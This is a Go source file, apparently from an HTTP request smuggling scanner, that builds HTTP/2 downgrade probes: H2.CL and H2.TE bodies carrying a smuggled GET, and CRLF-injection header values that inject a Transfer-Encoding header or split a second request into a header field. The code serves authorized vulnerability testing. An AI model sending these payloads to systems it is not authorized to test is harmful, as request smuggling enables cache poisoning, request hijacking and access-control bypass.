package payloads

import (
	"fmt"
	"strings"

	"github.com/R0X4R/smuggler/pkg"
)

// H2Probe is one HTTP/2 request with explicit headers and a downgrade body.
type H2Probe struct {
	Method  string
	Path    string
	Headers []pkg.Header
	Body    []byte
}

// forwardable converts CLI header lines into HTTP/2 fields, dropping framing headers.
func forwardable(headers []string) []pkg.Header {
	out := make([]pkg.Header, 0, len(headers))
	for _, h := range headers {
		name, value, ok := strings.Cut(h, ":")
		if !ok {
			continue
		}
		lower := strings.ToLower(strings.TrimSpace(name))
		switch lower {
		case "host", "content-length", "transfer-encoding", "connection", "keep-alive", "upgrade", "expect", "te":
			continue
		}
		out = append(out, pkg.Header{Name: lower, Value: strings.TrimSpace(value)})
	}
	return out
}

func smuggledGet(host, path string) []byte {
	return []byte(fmt.Sprintf("GET %s HTTP/1.1\r\nHost: %s\r\nX-Ignore: X\r\n\r\n", path, host))
}

// H2CL builds the H2.CL probe: a zero Content-Length with a request in DATA.
func H2CL(t *pkg.Target, headers []string, missing string) H2Probe {
	fields := append([]pkg.Header{{Name: "content-length", Value: "0"}}, forwardable(headers)...)
	return H2Probe{
		Method:  "POST",
		Path:    t.Path,
		Headers: fields,
		Body:    smuggledGet(t.HostHeader, missing),
	}
}

// H2TE builds the H2.TE probe: chunked TE with a zero chunk then a request.
func H2TE(t *pkg.Target, headers []string, missing string) H2Probe {
	fields := append([]pkg.Header{{Name: "transfer-encoding", Value: "chunked"}}, forwardable(headers)...)
	body := append([]byte("0\r\n\r\n"), smuggledGet(t.HostHeader, missing)...)
	return H2Probe{Method: "POST", Path: t.Path, Headers: fields, Body: body}
}

// H2CRLFVariants returns CRLF injection probes: TE injection and request splitting.
func H2CRLFVariants(t *pkg.Target, headers []string, missing string) []struct {
	Name  string
	Probe H2Probe
} {
	base := forwardable(headers)

	te := append([]pkg.Header{}, base...)
	te = append(te, pkg.Header{Name: "x-smuggle", Value: "bar\r\nTransfer-Encoding: chunked"})
	teBody := append([]byte("0\r\n\r\n"), smuggledGet(t.HostHeader, missing)...)

	split := append([]pkg.Header{}, base...)
	split = append(split, pkg.Header{Name: "x-smuggle", Value: "bar\r\n\r\n" + string(smuggledGet(t.HostHeader, missing))})

	return []struct {
		Name  string
		Probe H2Probe
	}{
		{Name: "te-value", Probe: H2Probe{Method: "POST", Path: t.Path, Headers: te, Body: teBody}},
		{Name: "split-value", Probe: H2Probe{Method: "GET", Path: t.Path, Headers: split}},
	}
}
